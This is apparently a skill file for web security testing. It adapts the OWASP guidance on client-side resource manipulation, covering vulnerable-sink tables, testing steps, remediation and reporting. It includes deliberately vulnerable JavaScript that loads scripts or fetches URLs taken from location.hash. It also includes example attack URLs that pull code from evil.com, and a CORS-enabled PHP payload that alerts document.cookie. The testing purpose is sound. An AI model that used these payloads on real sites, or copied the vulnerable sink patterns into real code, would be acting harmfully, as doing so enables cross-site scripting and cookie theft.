---
name: client-side-resource-manipulation
description: "Test whether an attacker controls the URL of a resource the page loads — script, iframe, link, XHR or WebSocket endpoints assigned from user-controlled data. Use when client-side code builds resource URLs from input, storage or the fragment."
---

# Client-side Resource Manipulation

> **[15 Client-side](../SKILL.md)** · [Methodology](../../../references/methodology.md) · [Rules of engagement](../../../CLAUDE.md)

## Objective

- Identify sinks with weak input validation.
- Assess the impact of the resource manipulation.

## References

- **WSTG (latest):** WSTG-CLNT-06 — https://wstg.owasp.org/latest/15-Client-side/06-Client-side_Resource_Manipulation/
- **WSTG 4.2:** WSTG-CLNT-06 — Testing for Client-side Resource Manipulation

## Technical Background

A client-side resource manipulation vulnerability is an input validation flaw. It occurs when an application accepts user-controlled input that specifies the path of a resource such as the source of an iframe, JavaScript, or the target of a `fetch()` or `XMLHttpRequest` call. This vulnerability consists of the ability to control the URLs that link to some resources present in a web page. The impact of this vulnerability varies, and it is usually adopted to conduct XSS attacks. This vulnerability makes it is possible to interfere with the expected application's behavior by causing it to load and render malicious objects.

The following JavaScript code shows a possible vulnerable script in which an attacker is able to control the `location.hash` (source) which reaches the attribute `src` of a script element. This particular case leads to a XSS attack as external JavaScript could be injected.

```html
<script>
    var d=document.createElement("script");
    if(location.hash.slice(1)) {
        d.src = location.hash.slice(1);
    }
    document.body.appendChild(d);
</script>
```

An attacker could target a victim by causing them to visit this URL:

`www.victim.com/#https://evil.com/js.js`

Where `js.js` contains:

```js
alert(document.cookie)
```

This would cause the alert to pop up on the victim's browser.

A more damaging scenario involves the possibility of controlling the URL called in a CORS request. Since CORS allows the target resource to be accessible by the requesting domain through a header-based approach, the attacker may ask the target page to load malicious content from its own website.

Here is an example of a vulnerable page:

```html
<b id="p"></b>
<script>
    fetch(location.hash.slice(1))
        .then(function (response) {
            return response.ok ? response.text() : Promise.reject(response.status);
        })
        .then(function (text) {
            document.getElementById('p').innerHTML = text;
        });
</script>
```

The `location.hash` is controlled by user input and is used for requesting an external resource, which will then be reflected through the construct `innerHTML`. An attacker could ask a victim to visit the following URL:

`www.victim.com/#https://evil.com/html.html`

With the payload handler for `html.html`:

```html
<?php
header('Access-Control-Allow-Origin: https://www.victim.com');
?>
<script>alert(document.cookie);</script>
```

## Manual Testing

To manually check for this type of vulnerability, identify whether the application employs inputs without correctly validating them. If so, these inputs are under the control of the user and could be used to specify external resources. Since there are many resources that could be included in the application (such as images, video, objects, CSS, and iframes), the client-side scripts that handle the associated URLs should be investigated for potential issues.

The following table shows possible injection points (sink) that should be checked:

| Resource Type   | Tag/Method                                | Sink   |
| --------------- | ----------------------------------------- | ------ |
| Frame           | iframe                                    | src    |
| Link            | a                                         | href   |
| AJAX Request    | `xhr.open(method, [url], true);` | URL    |
| CSS             | link                                      | href   |
| Image           | img                                       | src    |
| Object          | object                                    | data   |
| Script          | script                                    | src    |

The most interesting ones are those that allow to an attacker to include client-side code (for example JavaScript) that could lead to XSS vulnerabilities.

## Remediation

- Build resource URLs server-side, or from a fixed allowlist of identifiers mapped to known URLs.
- Never assign user-controlled data to `src`, `href`, `action` or worker and WebSocket endpoints without validating the scheme and host against an allowlist.
- Reject `javascript:`, `data:` and `blob:` schemes wherever a URL is expected.
- Constrain resource loading with CSP (`script-src`, `connect-src`, `frame-src`) so an injected URL cannot be fetched.

## Reporting

- **Suggested title:** Client-side Resource Manipulation in `<endpoint / parameter>`
- **Severity:** Stored/DOM XSS and cross-origin data theft are typically High; framing/redirects Low-Medium.
- **Mappings:** WSTG-CLNT-06 / WSTG 4.2 WSTG-CLNT-06; add CWE and OWASP Top 10 where applicable.

## Further Reading

- WSTG page: https://wstg.owasp.org/latest/15-Client-side/06-Client-side_Resource_Manipulation/
